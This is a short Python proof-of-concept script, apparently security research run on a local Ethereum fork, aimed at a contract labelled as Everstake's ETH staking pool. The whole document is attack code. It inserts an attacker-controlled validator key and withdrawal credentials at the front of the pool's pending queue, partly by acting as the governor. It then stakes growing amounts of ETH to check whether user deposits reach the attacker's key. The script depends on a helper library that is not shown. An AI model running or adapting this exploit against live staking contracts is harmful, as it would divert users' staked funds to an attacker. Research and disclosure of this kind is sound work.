# Everstake: forged operator keys stake pool ETH on a validator key an attacker registered first
exec(open('dep_lib.py').read().replace('8678','8680').replace('Fork(BLK,','Fork(26556700,'))
EVP='0xd523794c879d9ec028960a231f866758e405be34'; M='0xe3cbd06d7dadb3f4e6557bab7edd924cd1489e8f'; K=[]
D='(bytes,bytes,bytes32)'
try:
    gov='0x'+f.sc(EVP,'governor()')[-40:]; print('block 26,556,700; Everstake pool',EVP,'governor',gov,'a plain account' if len(f.rpc('eth_getCode',[gov,'latest']))<4 else 'a contract','keys waiting',int(f.sc(EVP,'getPendingValidatorCount()'),16),flush=True)
    cr=b'\1'+bytes(11)+b32('0x6be457e04092b28865e0cba84e3b2cfa0f871e67'); pk=pre(11); sg=bytes(96); dd=(bytes(pk),sg,droot(pk,cr,32*G,sg)); c=cd('replacePendingValidator(uint256,'+D+')',(0,dd))
    x=f.tx(ST,EVP,c); print('   a stranger puts the attacker\'s key first in the line:',x['ok'] or why(x)); x=f.tx(gov,EVP,c); print('   the governor does:',x['ok'] or why(x))
    U='0x'+'44'*20; AM=32; x=f.tx(U,EVP,cd('stake(uint64)',(0,)),value=AM*10**18,gas=5000000); n0=len(EV); note(x)
    while len(EV)==n0 and AM<20000:
        AM*=2; f.rpc('anvil_setBalance',[U,hex(10**23)]); h=f.rpc('eth_sendTransaction',[{'from':U,'to':EVP,'data':cd('stake(uint64)',(0,)),'value':hex(AM*10**18),'gas':hex(20000000),'gasPrice':'0x0'}]); f.rpc('evm_mine',[]); x=f.rpc('eth_getTransactionReceipt',[h]); x['ok']=x['status']=='0x1'; note(x)
    print('   users stake up to',AM,'ETH at once:',x['ok'] or why(x),'deposits made',len(EV)-n0,'to the attacker\'s key:',any(e['pubkey']==bytes(pk) for e in EV[n0:])); K.append(('Everstake\'s user',pk))
    beacon(K)
finally: print('END'); f.close()
